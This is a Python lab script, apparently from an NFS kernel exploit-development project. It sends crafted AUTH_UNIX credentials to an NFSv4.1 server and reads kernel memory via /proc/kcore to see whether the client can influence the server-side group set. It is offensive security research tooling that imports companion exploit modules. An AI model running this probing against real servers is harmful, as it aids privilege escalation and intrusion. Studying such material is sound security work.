#!/usr/bin/env python3
"""influence_probe.py -- can the AUTH_UNIX *client* influence the group set that
the auth.unix.gid listener returns?  Prime one fixed uid several times with
different wire gid vectors / gid / machname, read the replacement group_info
from /proc/kcore after each store, and compare address + contents.

LAB ONLY.
"""
import os
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST", "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT", "2049"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_PREFLIGHT", "0")
os.environ.setdefault("BOOT_ID", "inf%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL", "/tmp/tf_influence_%s.jsonl" % os.environ["BOOT_ID"])
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
HERE = os.path.dirname(os.path.abspath(__file__))
EXP = os.environ.get("EXP_DIR", "/home/lab/nfs2root/experiments")
for p in (EXP, HERE):
    if p not in sys.path:
        sys.path.insert(0, p)
import tf2_endgame2 as T                                      # noqa: E402
import zf_exploit3 as Z                                       # noqa: E402

UID = int(os.environ.get("INF_UID", "65534"))


def dec(addr):
    try:
        u, n = struct.unpack("<iI", T.KCX.read(addr, 8))
        if n > 512:
            return dict(usage=u, ngroups=n, err="absurd")
        g = list(struct.unpack_from("<%dI" % n, T.KCX.read(addr, 8 + 4 * n), 8)) if n else []
        return dict(usage=u, ngroups=n, gids=g)
    except Exception as exc:                                   # noqa: BLE001
        return dict(err=type(exc).__name__)


def main():
    if not T.KCX.on:
        return 3
    ch = T._new_chain()
    sid, cached, reqs = ch.new_slot_session(ch.p.maxresp_cached, T.SLOTS, "inf")
    sl = None
    for _ in range(4):
        sl = T.KCX.sess(sid)
        if sl:
            break
        time.sleep(2)
    if not sl:
        print("[!] no session", flush=True)
        return 3
    slotptr = T.KCX.q(sl + 176)
    # (gid, wire gid vector, machname)
    var = [
        (0, [1 + k for k in range(14)], b"gidprobe"),
        (777, [], b"otherhost"),
        (0, list(range(100, 114)), b"x" * 60),
        (12345, [999, 998, 997], b"zz"),
        (0, [], b"gidprobe"),
        (0, [1 + k for k in range(14)], b"gidprobe"),
        (UID, [UID], b"aliashost"),
    ]
    sq = 1
    rows = []
    for i, (gid, gids, host) in enumerate(var):
        st, _b, _f = ch.cn.sequence(sid, sq, 0, 0, tag=b"",
                                    cred=Z.cred_unix(UID, gid, gids, host=host),
                                    label="inf")
        if st == Z.E_MISORDERED:
            cur = struct.unpack_from("<I", T.KCX.read(slotptr, 4))[0]
            st, _b, _f = ch.cn.sequence(sid, cur, 0, 0, tag=b"",
                                        cred=Z.cred_unix(UID, gid, gids, host=host),
                                        label="inf")
            sq = cur
        if st != Z.E_OK:
            rows.append(dict(i=i, status=st, name=Z.status_name(st)))
            sq += 1
            continue
        sq += 1
        r = Z.parse_slot_bytes(T.KCX.read(slotptr, 96))
        d = dec(r["gi"])
        rows.append(dict(i=i, wire_gid=gid, wire_ngids=len(gids), host=host.decode(),
                         slot_uid=r["uid"], slot_gid=r["gid"],
                         gi="%#x" % r["gi"], **d))
        print("[i] #%d wire(gid=%d,n=%d,host=%s) -> slot(uid=%d,gid=%d) "
              "gi=%#x usage=%s ngroups=%s gids=%s"
              % (i, gid, len(gids), host.decode(), r["uid"], r["gid"],
                 r["gi"], d.get("usage"), d.get("ngroups"), d.get("gids")),
              flush=True)
    gis = {x.get("gi") for x in rows}
    cont = {(tuple(x.get("gids") or []), x.get("ngroups")) for x in rows
            if "ngroups" in x}
    print("[S] distinct gi=%d  distinct content=%s  wire influence=%s"
          % (len(gis), cont, "NONE" if len(cont) <= 1 else "YES"), flush=True)
    out = "/tmp/influence_%s.json" % os.environ["BOOT_ID"]
    import json
    json.dump(dict(uid=UID, rows=rows), open(out, "w"))
    print("[*] wrote", out, flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
